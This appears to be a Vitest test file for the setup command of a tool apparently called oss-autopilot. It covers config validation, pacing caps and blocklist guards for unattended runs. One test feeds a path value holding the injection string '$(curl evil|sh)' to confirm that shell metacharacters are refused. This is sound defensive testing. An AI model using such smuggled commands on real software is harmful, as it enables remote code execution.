/**
 * Tests for setup and check-setup commands
 */

import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';

vi.mock('../core/index.js', async () => {
  const actual = await vi.importActual<typeof import('../core/index.js')>('../core/index.js');
  return {
    ...actual,
    getStateManager: vi.fn(),
    maybeCheckpoint: vi.fn().mockResolvedValue(null),
    DEFAULT_CONFIG: {
      aiPolicyBlocklist: ['matplotlib/matplotlib'],
    },
  };
});

const { setMachinePathSpy } = vi.hoisted(() => ({
  setMachinePathSpy: vi.fn((_key: string, value = '') => value),
}));
vi.mock('../core/local-config.js', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../core/local-config.js')>();
  return {
    MACHINE_PATH_KEYS: ['issueListPath', 'skippedIssuesPath'],
    // Real check: a path with a shell metacharacter is refused before anything is set (#1934).
    assertSafeMachinePath: actual.assertSafeMachinePath,
    setMachinePath: setMachinePathSpy,
  };
});

vi.mock('./validation.js', () => ({
  validateGitHubUsername: vi.fn(),
}));

import { getStateManager, maybeCheckpoint, getSetupKeys } from '../core/index.js';
import { ValidationError } from '../core/errors.js';
import { runSetup, runCheckSetup } from './setup.js';
import { validateGitHubUsername } from './validation.js';
import type { SetupSetOutput, SetupRequiredOutput } from './setup.js';

const mockGetStateManager = vi.mocked(getStateManager);
const mockMaybeCheckpoint = vi.mocked(maybeCheckpoint);

const DEFAULT_CONFIG = {
  githubUsername: 'testuser',
  maxActivePRs: 10,
  dormantThresholdDays: 30,
  approachingDormantDays: 25,
  languages: ['typescript', 'javascript'],
  labels: ['good first issue', 'help wanted'],
  setupComplete: true,
  aiPolicyBlocklist: ['matplotlib/matplotlib'],
};

describe('runSetup', () => {
  const mockUpdateConfig = vi.fn();
  const mockMarkSetupComplete = vi.fn();

  beforeEach(() => {
    vi.clearAllMocks();
    mockGetStateManager.mockReturnValue({
      getState: vi.fn().mockReturnValue({ config: { ...DEFAULT_CONFIG } }),
      updateConfig: mockUpdateConfig,
      markSetupComplete: mockMarkSetupComplete,
      batch: (fn: () => void) => fn(),
    } as any);
  });

  it('should return setup status when already complete', async () => {
    const result = await runSetup({});

    expect(result).toEqual(
      expect.objectContaining({
        setupComplete: true,
        config: expect.objectContaining({
          githubUsername: 'testuser',
          maxActivePRs: 10,
        }),
      }),
    );
  });

  it('shows values a newer release added as stored, and an unknown persistence mode as local (#2005)', async () => {
    mockGetStateManager.mockReturnValue({
      getState: vi.fn().mockReturnValue({
        config: { ...DEFAULT_CONFIG, persistence: 'gist-v2', scope: ['expert'], projectCategories: ['gaming'] },
      }),
    } as any);

    const result = await runSetup({});

    expect(result).toMatchObject({
      config: { persistence: 'local', scope: ['expert'], projectCategories: ['gaming'] },
    });
  });

  it('should return setup prompts when setup is incomplete', async () => {
    mockGetStateManager.mockReturnValue({
      getState: vi.fn().mockReturnValue({ config: { ...DEFAULT_CONFIG, setupComplete: false } }),
      updateConfig: mockUpdateConfig,
      batch: (fn: () => void) => fn(),
    } as any);

    const result = (await runSetup({})) as SetupRequiredOutput;

    expect(result.setupRequired).toBe(true);
    expect(result.prompts).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ setting: 'username' }),
        expect.objectContaining({ setting: 'maxActivePRs' }),
      ]),
    );
  });

  it('should return setup prompts when --reset is used', async () => {
    const result = (await runSetup({ reset: true })) as SetupRequiredOutput;

    expect(result.setupRequired).toBe(true);
  });

  it('should apply --set settings correctly', async () => {
    const result = (await runSetup({ set: ['username=newuser', 'maxActivePRs=5'] })) as SetupSetOutput;

    expect(mockUpdateConfig).toHaveBeenCalledWith({ githubUsername: 'newuser' });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ maxActivePRs: 5 });
    expect(result).toEqual(
      expect.objectContaining({
        success: true,
        settings: expect.objectContaining({
          username: 'newuser',
          maxActivePRs: '5',
        }),
      }),
    );
  });

  it('sets the per-repo open-PR caps and rejects negatives', async () => {
    const result = (await runSetup({ set: ['maxOpenPRsPerRepo=3', 'maxOpenPRsColdRepo=0'] })) as SetupSetOutput;

    expect(mockUpdateConfig).toHaveBeenCalledWith({ maxOpenPRsPerRepo: 3 });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ maxOpenPRsColdRepo: 0 });
    expect(result.settings).toEqual({ maxOpenPRsPerRepo: '3', maxOpenPRsColdRepo: '0' });
    await expect(runSetup({ set: ['maxOpenPRsPerRepo=-1'] })).rejects.toThrow();
  });

  it('sets maxConcurrentImplementations (#1856), accepting 0 and rejecting negatives', async () => {
    const result = (await runSetup({ set: ['maxConcurrentImplementations=0'] })) as SetupSetOutput;

    expect(mockUpdateConfig).toHaveBeenCalledWith({ maxConcurrentImplementations: 0 });
    expect(result.settings).toEqual({ maxConcurrentImplementations: '0' });
    await expect(runSetup({ set: ['maxConcurrentImplementations=-2'] })).rejects.toThrow();
    expect(getSetupKeys()).toContain('maxConcurrentImplementations');
  });

  it('should handle languages setting with comma-separated values', async () => {
    await runSetup({ set: ['languages=python,rust,go'] });

    expect(mockUpdateConfig).toHaveBeenCalledWith({ languages: ['python', 'rust', 'go'] });
  });

  it('should handle complete=true setting', async () => {
    await runSetup({ set: ['complete=true'] });

    expect(mockMarkSetupComplete).toHaveBeenCalled();
  });

  it('should handle squashByDefault with ask value', async () => {
    await runSetup({ set: ['squashByDefault=ask'] });

    expect(mockUpdateConfig).toHaveBeenCalledWith({ squashByDefault: 'ask' });
  });

  it('should handle includeDocIssues setting', async () => {
    await runSetup({ set: ['includeDocIssues=true'] });

    expect(mockUpdateConfig).toHaveBeenCalledWith({ includeDocIssues: true });
  });

  it('should filter invalid aiPolicyBlocklist entries', async () => {
    const consoleSpy = vi.spyOn(console, 'warn').mockImplementation(() => {});

    await runSetup({ set: ['aiPolicyBlocklist=valid/repo,invalid-entry'] });

    expect(mockUpdateConfig).toHaveBeenCalledWith({ aiPolicyBlocklist: ['valid/repo'] });
    consoleSpy.mockRestore();
  });

  describe('pacing caps (#1911)', () => {
    afterEach(() => {
      vi.unstubAllEnvs();
    });

    it('sets a cap, and clears it with 0 or an empty value', async () => {
      const result = (await runSetup({ set: ['maxNewPrsPerDay=5', 'maxNewForksPerDay=2'] })) as SetupSetOutput;
      expect(mockUpdateConfig).toHaveBeenCalledWith({ maxNewPrsPerDay: 5 });
      expect(mockUpdateConfig).toHaveBeenCalledWith({ maxNewForksPerDay: 2 });
      expect(result.settings).toEqual({ maxNewPrsPerDay: '5', maxNewForksPerDay: '2' });

      const cleared = (await runSetup({ set: ['maxNewPrsPerDay=0', 'maxNewForksPerDay='] })) as SetupSetOutput;
      expect(mockUpdateConfig).toHaveBeenCalledWith({ maxNewPrsPerDay: undefined });
      expect(mockUpdateConfig).toHaveBeenCalledWith({ maxNewForksPerDay: undefined });
      expect(cleared.settings).toEqual({ maxNewPrsPerDay: '(no cap)', maxNewForksPerDay: '(no cap)' });
      await expect(runSetup({ set: ['maxNewPrsPerDay=-1'] })).rejects.toThrow();
    });

    describe('with a cap of 5 set', () => {
      beforeEach(() => {
        mockGetStateManager.mockReturnValue({
          getState: vi.fn().mockReturnValue({ config: { ...DEFAULT_CONFIG, maxNewPrsPerDay: 5 } }),
          updateConfig: mockUpdateConfig,
          batch: (fn: () => void) => fn(),
        } as any);
      });

      it.each([['maxNewPrsPerDay=9'], ['maxNewPrsPerDay=0'], ['maxNewPrsPerDay=']])(
        'refuses raising or clearing a set cap (%s) during an unattended run',
        async (setting) => {
          vi.stubEnv('OSS_AUTOPILOT_UNATTENDED', '1');
          await expect(runSetup({ set: ['languages=go', setting] })).rejects.toThrow(
            /Refusing to raise or clear maxNewPrsPerDay during an unattended run/,
          );
          expect(mockUpdateConfig).not.toHaveBeenCalled();
        },
      );

      describe('on a config that keeps what is applied', () => {
        let config: Record<string, unknown>;

        beforeEach(() => {
          vi.stubEnv('OSS_AUTOPILOT_UNATTENDED', '1');
          config = { ...DEFAULT_CONFIG, maxNewPrsPerDay: 5 };
          mockUpdateConfig.mockImplementation((patch: object) => Object.assign(config, patch));
          mockGetStateManager.mockReturnValue({
            getState: () => ({ config }),
            updateConfig: mockUpdateConfig,
            batch: (fn: () => void) => fn(),
          } as any);
        });

        afterEach(() => {
          mockUpdateConfig.mockReset();
        });

        it.each([
          [['maxNewPrsPerDay=4', 'maxNewPrsPerDay=2'], 2],
          [['maxNewPrsPerDay=3', 'maxNewPrsPerDay=5'], 5],
        ])('applies only the last of a repeated key, also when the set runs again: %j', async (set, cap) => {
          mockMaybeCheckpoint.mockImplementationOnce((_sm, _module, reapply) => {
            reapply?.();
            return Promise.resolve(null);
          });
          await runSetup({ set });
          expect(config.maxNewPrsPerDay).toBe(cap);
        });

        it('applies nothing on a Gist refresh that brings a lower cap', async () => {
          mockMaybeCheckpoint.mockImplementationOnce((_sm, _module, reapply) => {
            config = { ...DEFAULT_CONFIG, maxNewPrsPerDay: 2 };
            expect(reapply).toThrow(/Refusing to raise or clear maxNewPrsPerDay/);
            return Promise.resolve('LOST');
          });
          await runSetup({ set: ['languages=go', 'maxNewPrsPerDay=4'] });
          expect(config).toEqual({ ...DEFAULT_CONFIG, maxNewPrsPerDay: 2 });
        });
      });

      it('still lowers a set cap, or sets a first one, during an unattended run', async () => {
        vi.stubEnv('OSS_AUTOPILOT_UNATTENDED', '1');
        await runSetup({ set: ['maxNewPrsPerDay=3', 'maxNewForksPerDay=1'] });
        expect(mockUpdateConfig).toHaveBeenCalledWith({ maxNewPrsPerDay: 3 });
        expect(mockUpdateConfig).toHaveBeenCalledWith({ maxNewForksPerDay: 1 });
      });
    });
  });

  describe('aiPolicyBlocklist during an unattended run (#2036)', () => {
    afterEach(() => {
      vi.unstubAllEnvs();
    });

    it.each([
      ['an empty value', ['aiPolicyBlocklist=']],
      ['a value that drops a repo', ['aiPolicyBlocklist=other/repo']],
      ['a drop after a harmless pair', ['languages=go', 'aiPolicyBlocklist=']],
    ])('refuses %s before applying anything', async (_label, set) => {
      vi.stubEnv('OSS_AUTOPILOT_UNATTENDED', '1');
      await expect(runSetup({ set })).rejects.toThrow(
        /Refusing to remove repos from aiPolicyBlocklist during an unattended run/,
      );
      expect(mockUpdateConfig).not.toHaveBeenCalled();
    });

    it('still adds repos, and keeps a repo whatever its case', async () => {
      vi.stubEnv('OSS_AUTOPILOT_UNATTENDED', '1');
      await runSetup({ set: ['aiPolicyBlocklist=Matplotlib/Matplotlib, other/repo'] });
      expect(mockUpdateConfig).toHaveBeenCalledWith({ aiPolicyBlocklist: ['Matplotlib/Matplotlib', 'other/repo'] });
    });

    it('refuses a repeated key that shrinks the list in two steps, before applying either', async () => {
      vi.stubEnv('OSS_AUTOPILOT_UNATTENDED', '1');
      await expect(
        runSetup({ set: ['aiPolicyBlocklist=matplotlib/matplotlib,other/repo', 'aiPolicyBlocklist=other/repo'] }),
      ).rejects.toThrow(/Refusing to remove repos from aiPolicyBlocklist/);
      expect(mockUpdateConfig).not.toHaveBeenCalled();
    });

    it('compares against what is stored: an entry dropped as invalid counts as removed', async () => {
      vi.stubEnv('OSS_AUTOPILOT_UNATTENDED', '1');
      mockGetStateManager.mockReturnValue({
        getState: vi.fn().mockReturnValue({ config: { ...DEFAULT_CONFIG, aiPolicyBlocklist: ['a/b/c', 'ok/repo'] } }),
        updateConfig: mockUpdateConfig,
        batch: (fn: () => void) => fn(),
      } as any);
      await expect(runSetup({ set: ['aiPolicyBlocklist=a/b/c,ok/repo'] })).rejects.toThrow(
        /Refusing to remove repos from aiPolicyBlocklist/,
      );
      expect(mockUpdateConfig).not.toHaveBeenCalled();
    });

    it('allows an all-invalid value, which leaves the list as is', async () => {
      vi.stubEnv('OSS_AUTOPILOT_UNATTENDED', '1');
      await runSetup({ set: ['aiPolicyBlocklist=not-a-repo'] });
      expect(mockUpdateConfig).not.toHaveBeenCalled();
    });

    it('re-checks on the Gist conflict re-apply, against the refreshed list', async () => {
      vi.stubEnv('OSS_AUTOPILOT_UNATTENDED', '1');
      const state = { config: { ...DEFAULT_CONFIG } };
      mockGetStateManager.mockReturnValue({
        getState: () => state,
        updateConfig: mockUpdateConfig,
        batch: (fn: () => void) => fn(),
      } as any);
      // Another machine added a repo; the conflict path re-applies this set on that list.
      mockMaybeCheckpoint.mockImplementationOnce((_sm, _module, reapply) => {
        state.config = { ...state.config, aiPolicyBlocklist: ['matplotlib/matplotlib', 'added/elsewhere'] };
        reapply?.();
        return Promise.resolve(null);
      });
      await expect(runSetup({ set: ['aiPolicyBlocklist=matplotlib/matplotlib,new/repo'] })).rejects.toThrow(
        /Refusing to remove repos from aiPolicyBlocklist/,
      );
    });

    it('lets an attended run shrink the list', async () => {
      await runSetup({ set: ['aiPolicyBlocklist='] });
      expect(mockUpdateConfig).toHaveBeenCalledWith({ aiPolicyBlocklist: [] });
    });
  });

  it('should set avoidRepos as a whole-list replace, filtering invalid entries (#1464)', async () => {
    const result = (await runSetup({ set: ['avoidRepos=owner/repo,other/repo,not-a-repo'] })) as SetupSetOutput;

    expect(mockUpdateConfig).toHaveBeenCalledWith({ avoidRepos: ['owner/repo', 'other/repo'] });
    expect(result.warnings).toEqual(expect.arrayContaining([expect.stringContaining('not-a-repo')]));
  });

  it('should warn and not update avoidRepos when all entries are invalid (#1464)', async () => {
    const result = (await runSetup({ set: ['avoidRepos=not-a-repo'] })) as SetupSetOutput;

    expect(result.warnings).toEqual(expect.arrayContaining([expect.stringContaining('All entries were invalid')]));
    expect(result.settings).not.toHaveProperty('avoidRepos');
    expect(mockUpdateConfig).not.toHaveBeenCalledWith(expect.objectContaining({ avoidRepos: expect.anything() }));
  });

  it('should clear avoidRepos when set to an empty value (#1464)', async () => {
    const result = (await runSetup({ set: ['avoidRepos='] })) as SetupSetOutput;

    expect(mockUpdateConfig).toHaveBeenCalledWith({ avoidRepos: [] });
    expect(result.settings.avoidRepos).toBe('(empty)');
  });

  it('should set boostIssueTypes as a deduped whole-list replace (#1464)', async () => {
    await runSetup({ set: ['boostIssueTypes=bug,good first issue,bug'] });

    expect(mockUpdateConfig).toHaveBeenCalledWith({ boostIssueTypes: ['bug', 'good first issue'] });
  });

  it('should clear boostIssueTypes when set to an empty value (#1464)', async () => {
    const result = (await runSetup({ set: ['boostIssueTypes='] })) as SetupSetOutput;

    expect(mockUpdateConfig).toHaveBeenCalledWith({ boostIssueTypes: [] });
    expect(result.settings.boostIssueTypes).toBe('(empty)');
  });

  it('should handle dormantDays setting', async () => {
    await runSetup({ set: ['dormantDays=14'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ dormantThresholdDays: 14 });
  });

  // Regression: every key the registry advertises as `settableVia: 'setup'` must
  // have a switch handler in runSetup. Three keys (skipBroadWhenSufficientResults,
  // healthCheckFreshnessMinutes, reviewMaxPasses) shipped advertised-but-unhandled,
  // so `setup --set <key>=…` hit the `default` branch and threw the self-referential
  // "Unknown setting … Did you mean <same key>?" error. Probe with '1' (a valid
  // value for the numeric keys, harmless for the rest): a handled key never yields
  // the unknown-key error; an unhandled key always does.
  it('handles every settableVia:setup registry key (no unknown-key error)', async () => {
    const unhandled: string[] = [];
    for (const key of getSetupKeys()) {
      try {
        await runSetup({ set: [`${key}=1`] });
      } catch (err) {
        const message = err instanceof Error ? err.message : String(err);
        if (/Unknown setting|Did you mean/.test(message)) {
          unhandled.push(key);
        }
      }
    }
    expect(unhandled).toEqual([]);
  });

  it('should handle skipBroadWhenSufficientResults setting', async () => {
    const result = (await runSetup({ set: ['skipBroadWhenSufficientResults=5'] })) as SetupSetOutput;
    expect(mockUpdateConfig).toHaveBeenCalledWith({ skipBroadWhenSufficientResults: 5 });
    expect(result.settings.skipBroadWhenSufficientResults).toBe('5');
  });

  it('should allow skipBroadWhenSufficientResults=0 (always run broad phase)', async () => {
    await runSetup({ set: ['skipBroadWhenSufficientResults=0'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ skipBroadWhenSufficientResults: 0 });
  });

  it('should reject a negative skipBroadWhenSufficientResults', async () => {
    await expect(runSetup({ set: ['skipBroadWhenSufficientResults=-1'] })).rejects.toThrow(/non-negative integer/);
    expect(mockUpdateConfig).not.toHaveBeenCalled();
  });

  it.each(['warm', 'off'] as const)('should handle complexIssues=%s', async (value) => {
    const result = (await runSetup({ set: [`complexIssues=${value}`] })) as SetupSetOutput;
    expect(mockUpdateConfig).toHaveBeenCalledWith({ complexIssues: value });
    expect(result.settings.complexIssues).toBe(value);
  });

  it.each(['anchor', 'WARM', '', 'true'])('should reject complexIssues=%j', async (value) => {
    await expect(runSetup({ set: [`complexIssues=${value}`] })).rejects.toThrow(/Must be "off" or "warm"/);
    expect(mockUpdateConfig).not.toHaveBeenCalled();
  });

  it('should handle healthCheckFreshnessMinutes setting', async () => {
    await runSetup({ set: ['healthCheckFreshnessMinutes=45'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ healthCheckFreshnessMinutes: 45 });
  });

  it('should reject a non-positive healthCheckFreshnessMinutes', async () => {
    await expect(runSetup({ set: ['healthCheckFreshnessMinutes=0'] })).rejects.toThrow(/positive integer/);
  });

  it('should handle reviewMaxPasses setting', async () => {
    await runSetup({ set: ['reviewMaxPasses=4'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ reviewMaxPasses: 4 });
  });

  it('should handle approachingDays setting', async () => {
    await runSetup({ set: ['approachingDays=10'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ approachingDormantDays: 10 });
  });

  it('should handle labels setting', async () => {
    await runSetup({ set: ['labels=bug,feature'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ labels: ['bug', 'feature'] });
  });

  it('should handle squashByDefault=true', async () => {
    await runSetup({ set: ['squashByDefault=true'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ squashByDefault: true });
  });

  it('should handle squashByDefault=false', async () => {
    await runSetup({ set: ['squashByDefault=false'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ squashByDefault: false });
  });

  it('should handle minStars setting', async () => {
    await runSetup({ set: ['minStars=100'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ minStars: 100 });
  });

  it('should throw for minStars with non-numeric value', async () => {
    await expect(runSetup({ set: ['minStars=abc'] })).rejects.toThrow('Invalid value for minStars');
  });

  it('should accept minStars=0', async () => {
    await runSetup({ set: ['minStars=0'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ minStars: 0 });
  });

  it('should handle includeDocIssues=false', async () => {
    await runSetup({ set: ['includeDocIssues=false'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ includeDocIssues: false });
  });

  it('should warn for all-invalid aiPolicyBlocklist entries', async () => {
    const result = await runSetup({ set: ['aiPolicyBlocklist=not-a-repo'] });

    expect(result).toHaveProperty('warnings');
    expect(result).not.toHaveProperty('settings.aiPolicyBlocklist');
    if ('warnings' in result && result.warnings) {
      // eslint-disable-next-line vitest/no-conditional-expect -- type guard: the assertion above already pins this branch
      expect(result.warnings).toEqual(expect.arrayContaining([expect.stringContaining('All entries were invalid')]));
    }
    expect(mockUpdateConfig).not.toHaveBeenCalledWith(
      expect.objectContaining({ aiPolicyBlocklist: expect.anything() }),
    );
  });

  it('should reject unknown setting with a did-you-mean suggestion', async () => {
    await expect(runSetup({ set: ['usrname=value'] })).rejects.toThrow(/Unknown setting "usrname"/);
    await expect(runSetup({ set: ['usrname=value'] })).rejects.toThrow(/did you mean "username"/i);
  });

  it('should reject totally-unrecognized keys but still point at --list-keys', async () => {
    await expect(runSetup({ set: ['totallyBogus=value'] })).rejects.toThrow(/config --list-keys/);
  });

  it('rejects unknown keys before applying any valid ones in the same batch', async () => {
    // If a --set list contains an unknown key, no state mutations from the batch
    // should be applied (avoids partial-update drift in long-running consumers
    // like the MCP server that share the StateManager singleton).
    await expect(runSetup({ set: ['username=valid', 'totallyBogus=x'] })).rejects.toThrow(/Unknown setting/);
    expect(mockUpdateConfig).not.toHaveBeenCalled();
  });

  it('should set maxIssueAgeDays', async () => {
    const result = (await runSetup({ set: ['maxIssueAgeDays=60'] })) as SetupSetOutput;

    expect(mockUpdateConfig).toHaveBeenCalledWith({ maxIssueAgeDays: 60 });
    expect(result.settings).toMatchObject({ maxIssueAgeDays: '60' });
  });

  it('should reject invalid maxIssueAgeDays', async () => {
    await expect(runSetup({ set: ['maxIssueAgeDays=0'] })).rejects.toThrow(/positive integer/);
    await expect(runSetup({ set: ['maxIssueAgeDays=-5'] })).rejects.toThrow(/positive integer/);
  });

  it('should set minRepoScoreThreshold', async () => {
    const result = (await runSetup({ set: ['minRepoScoreThreshold=0'] })) as SetupSetOutput;

    expect(mockUpdateConfig).toHaveBeenCalledWith({ minRepoScoreThreshold: 0 });
    expect(result.settings).toMatchObject({ minRepoScoreThreshold: '0' });
  });

  it('should reject negative minRepoScoreThreshold', async () => {
    await expect(runSetup({ set: ['minRepoScoreThreshold=-1'] })).rejects.toThrow(/integer from 0 to 10/);
  });

  it('should set skippedIssuesPath', async () => {
    const result = (await runSetup({ set: ['skippedIssuesPath=/tmp/skip.txt'] })) as SetupSetOutput;

    expect(setMachinePathSpy).toHaveBeenCalledWith('skippedIssuesPath', '/tmp/skip.txt');
    expect(mockUpdateConfig).not.toHaveBeenCalled();
    expect(result.settings).toMatchObject({ skippedIssuesPath: '/tmp/skip.txt' });
  });

  it('refuses a path with a shell metacharacter before applying any setting (#1934)', async () => {
    await expect(runSetup({ set: ['languages=go', 'issueListPath=/tmp/list$(curl evil|sh).md'] })).rejects.toThrow(
      /a path may not contain/,
    );
    expect(mockUpdateConfig).not.toHaveBeenCalled();
    expect(setMachinePathSpy).not.toHaveBeenCalled();
  });

  it('skips the Gist checkpoint when every key set is machine-local (#1950)', async () => {
    await runSetup({ set: ['issueListPath=/tmp/list.md', 'skippedIssuesPath=/tmp/skip.txt'] });

    expect(mockMaybeCheckpoint).not.toHaveBeenCalled();
  });

  it('still checkpoints when a machine-local key is set together with a synced one', async () => {
    await runSetup({ set: ['issueListPath=/tmp/list.md', 'maxActivePRs=7'] });

    expect(mockMaybeCheckpoint).toHaveBeenCalledTimes(1);
  });

  it('should clear skippedIssuesPath when value is empty', async () => {
    const result = (await runSetup({ set: ['skippedIssuesPath='] })) as SetupSetOutput;

    expect(setMachinePathSpy).toHaveBeenCalledWith('skippedIssuesPath', undefined);
    expect(result.settings).toMatchObject({ skippedIssuesPath: '(cleared)' });
  });

  it('should set autoExtractLearnings to false (#1696)', async () => {
    const result = (await runSetup({ set: ['autoExtractLearnings=false'] })) as SetupSetOutput;

    expect(mockUpdateConfig).toHaveBeenCalledWith({ autoExtractLearnings: false });
    expect(result.settings).toMatchObject({ autoExtractLearnings: 'false' });
  });

  it('should reject a non-boolean autoExtractLearnings', async () => {
    await expect(runSetup({ set: ['autoExtractLearnings=maybe'] })).rejects.toThrow(/Must be "true" or "false"/);
  });

  it('should set autoFormatBeforePush to true', async () => {
    const result = (await runSetup({ set: ['autoFormatBeforePush=true'] })) as SetupSetOutput;

    expect(mockUpdateConfig).toHaveBeenCalledWith({ autoFormatBeforePush: true });
    expect(result.settings).toMatchObject({ autoFormatBeforePush: 'true' });
  });

  it.each(['autoFormatBeforePush=true', 'trustOwnRepoWrites=true', 'healthCheckFreshnessMinutes=45'])(
    'stores the retired %s and warns that nothing reads it (#1948)',
    async (pair) => {
      const [key] = pair.split('=', 1);
      const result = (await runSetup({ set: [pair] })) as SetupSetOutput;
      expect(mockUpdateConfig).toHaveBeenCalledTimes(1);
      expect(result.warnings).toContain(
        `${key} is retired and not read by oss-autopilot; it is kept for compatibility`,
      );
    },
  );

  it('should set autoFormatBeforePush to false', async () => {
    const result = (await runSetup({ set: ['autoFormatBeforePush=false'] })) as SetupSetOutput;

    expect(mockUpdateConfig).toHaveBeenCalledWith({ autoFormatBeforePush: false });
    expect(result.settings).toMatchObject({ autoFormatBeforePush: 'false' });
  });

  it('should reject non-boolean autoFormatBeforePush values', async () => {
    await expect(runSetup({ set: ['autoFormatBeforePush=yes'] })).rejects.toThrow(/must be "true" or "false"/i);
  });

  it('should reject complete with any value but true', async () => {
    await expect(runSetup({ set: ['complete=false'] })).rejects.toThrow(/complete was not changed/);
    expect(mockMarkSetupComplete).not.toHaveBeenCalled();
  });

  describe('values a setting cannot store (#2154, #2182)', () => {
    it.each(['languages', 'labels'])('%s drops empty entries, and an empty value clears the list', async (key) => {
      const trimmed = (await runSetup({ set: [`${key}=go, ,rust,,go`] })) as SetupSetOutput;
      expect(mockUpdateConfig).toHaveBeenLastCalledWith({ [key]: ['go', 'rust'] });
      expect(trimmed.settings[key]).toBe('go, rust');

      const cleared = (await runSetup({ set: [`${key}=`] })) as SetupSetOutput;
      expect(mockUpdateConfig).toHaveBeenLastCalledWith({ [key]: [] });
      expect(cleared.settings[key]).toBe('(empty)');
    });

    it.each([
      'squashByDefault=no',
      'squashByDefault=',
      'includeDocIssues=yes',
      'includeDocIssues=TRUE',
      'trustOwnRepoWrites=1',
      'minRepoScoreThreshold=50',
      'minRepoScoreThreshold=11',
      'minRepoScoreThreshold=',
      'diffTool=vs-code',
      'scope=Beginner',
      'projectCategories=dev-tools',
      'preferredOrgs=vercel/next.js',
      'untrackedOrgs=my_employer',
      'untrackedOrgs=my employer',
      'approachingDays=30',
      'approachingDays=45',
      'languages',
      'aiPolicyBlocklist',
      'maxActivePRs=x',
      'maxOpenPRsPerRepo=x',
      'maxOpenPRsColdRepo=x',
      'maxConcurrentImplementations=x',
      'minStars=x',
      'skipBroadWhenSufficientResults=x',
      'maxIssueAgeDays=0',
      'healthCheckFreshnessMinutes=0',
      'reviewMaxPasses=0',
      'persistence=cloud',
      'complexIssues=anchor',
    ])('rejects %s before applying any pair', async (setting) => {
      const set = ['languages=go', 'issueListPath=/tmp/list.md', setting];
      await expect(runSetup({ set })).rejects.toBeInstanceOf(ValidationError);
      expect(mockUpdateConfig).not.toHaveBeenCalled();
      expect(setMachinePathSpy).not.toHaveBeenCalled();
      expect(mockMaybeCheckpoint).not.toHaveBeenCalled();
    });

    it.each(['dormantDays', 'approachingDays'])(
      'rejects a bad %s before applying any pair, also when a later pair repeats the key',
      async (key) => {
        await expect(runSetup({ set: ['languages=go', `${key}=x`, `${key}=20`] })).rejects.toThrow(/positive integer/);
        expect(mockUpdateConfig).not.toHaveBeenCalled();
      },
    );

    it('rejects a bad username before applying any pair', async () => {
      vi.mocked(validateGitHubUsername).mockImplementationOnce(() => {
        throw new ValidationError('GitHub username cannot start with a hyphen.');
      });
      const set = ['languages=go', 'issueListPath=/tmp/list.md', 'username=-bad'];
      await expect(runSetup({ set })).rejects.toThrow(/cannot start with a hyphen/);
      expect(mockUpdateConfig).not.toHaveBeenCalled();
      expect(setMachinePathSpy).not.toHaveBeenCalled();
    });

    it.each(['minStars=', 'maxActivePRs= ', 'maxOpenPRsColdRepo='])(
      'rejects the empty number in "%s" instead of storing 0',
      async (setting) => {
        await expect(runSetup({ set: [setting] })).rejects.toThrow(/non-negative integer/);
        expect(mockUpdateConfig).not.toHaveBeenCalled();
      },
    );

    it('applies nothing when a Gist refresh brings a dormantDays below the new approachingDays', async () => {
      const state = { config: { ...DEFAULT_CONFIG } };
      mockGetStateManager.mockReturnValue({
        getState: () => state,
        updateConfig: mockUpdateConfig,
        batch: (fn: () => void) => fn(),
      } as any);
      mockMaybeCheckpoint.mockImplementationOnce((_sm, _module, reapply) => {
        state.config = { ...state.config, dormantThresholdDays: 20 };
        mockUpdateConfig.mockClear();
        expect(reapply).toThrow(/must be below dormantDays \(20\)/);
        return Promise.resolve('LOST');
      });

      await runSetup({ set: ['approachingDays=22'] });
      expect(mockUpdateConfig).not.toHaveBeenCalled();
    });

    it('accepts the top of the score scale', async () => {
      await runSetup({ set: ['minRepoScoreThreshold=10'] });
      expect(mockUpdateConfig).toHaveBeenCalledWith({ minRepoScoreThreshold: 10 });
    });

    it('names what was wrong when no list entry is valid', async () => {
      await expect(runSetup({ set: ['untrackedOrgs=my_employer'] })).rejects.toThrow(
        /untrackedOrgs was not changed: no valid entry\. "my_employer" is not a valid GitHub organization name/,
      );
    });

    it.each([[['dormantDays=60', 'approachingDays=45']], [['approachingDays=45', 'dormantDays=60']]])(
      'checks approachingDays against the dormantDays set with it: %j',
      async (set) => {
        const result = (await runSetup({ set })) as SetupSetOutput;
        expect(result.settings).toEqual({ dormantDays: '60', approachingDays: '45' });
        expect(result.warnings).toBeUndefined();
      },
    );

    it('warns when a lower dormantDays leaves the stored approachingDays without effect', async () => {
      const result = (await runSetup({ set: ['dormantDays=14'] })) as SetupSetOutput;
      expect(mockUpdateConfig).toHaveBeenCalledWith({ dormantThresholdDays: 14 });
      expect(result.warnings).toEqual([expect.stringContaining('approachingDays (25) is not below dormantDays (14)')]);
    });
  });

  it('should handle setting with equals in value', async () => {
    await runSetup({ set: ['username=user=name'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ githubUsername: 'user=name' });
  });

  it('should handle empty set array', async () => {
    const result = await runSetup({ set: [] });
    // No --set values means show status
    expect(result).toEqual(expect.objectContaining({ setupComplete: true }));
  });

  it('should handle valid projectCategories', async () => {
    const result = (await runSetup({ set: ['projectCategories=devtools,nonprofit'] })) as SetupSetOutput;
    expect(mockUpdateConfig).toHaveBeenCalledWith({ projectCategories: ['devtools', 'nonprofit'] });
    expect(result.settings.projectCategories).toBe('devtools, nonprofit');
  });

  it('should warn for invalid projectCategories', async () => {
    const result = (await runSetup({ set: ['projectCategories=devtools,invalid-cat'] })) as SetupSetOutput;
    expect(mockUpdateConfig).toHaveBeenCalledWith({ projectCategories: ['devtools'] });
    expect(result.warnings).toEqual(expect.arrayContaining([expect.stringContaining('Unknown project categories')]));
  });

  it('should clear projectCategories when set to an empty value', async () => {
    const result = (await runSetup({ set: ['projectCategories='] })) as SetupSetOutput;
